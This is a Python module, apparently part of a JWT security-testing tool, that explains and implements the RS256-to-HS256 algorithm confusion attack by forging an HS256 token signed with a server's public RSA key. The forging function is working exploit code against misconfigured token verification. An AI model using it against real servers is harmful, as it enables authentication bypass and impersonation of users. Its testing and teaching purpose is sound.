"""
alg_confusion.py — the RS256-to-HS256 "algorithm confusion" attack.

Background: RS256 is asymmetric — the server signs with a PRIVATE key and
verifies with a PUBLIC key (often published openly, e.g. at a JWKS
endpoint, or just bundled in a mobile app/frontend JS bundle). HS256 is
symmetric — the same secret both signs and verifies.

The bug: if a server's verification code does something like
`jwt.decode(token, server_public_key, algorithms=["RS256", "HS256"])` —
accepting the token's OWN "alg" header to decide which algorithm to use,
rather than pinning exactly one — an attacker can take the (public, known)
RSA public key, use it as if it were an HS256 shared secret, and forge a
token the server will happily verify using HMAC against that same public
key. The server ends up "verifying" a token against a key an attacker
also has, defeating asymmetric signing entirely.

This module builds that forged token. Actually getting the server to
accept it requires the specific misconfiguration above — it's a real,
well-documented attack class, not guaranteed to work against every RS256
API, which is exactly why it's worth a dedicated check rather than
assuming.
"""

from core.encoder import b64url_encode
import json
import hmac
import hashlib


def forge_hs256_using_rsa_public_key(header: dict, payload: dict, rsa_public_key_pem: str) -> str:
    """
    Builds a token with alg=HS256, signed using the RSA public key's raw
    PEM text as the HMAC secret — the core of the confusion attack.
    """
    header = dict(header, alg="HS256")
    header_b64 = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{header_b64}.{payload_b64}".encode()

    # The key insight of this attack: use the PUBLIC key's bytes as the
    # "secret" for a symmetric HMAC signature.
    secret_bytes = rsa_public_key_pem.encode()
    signature = hmac.new(secret_bytes, signing_input, hashlib.sha256).digest()
    signature_b64 = b64url_encode(signature)

    return f"{header_b64}.{payload_b64}.{signature_b64}"
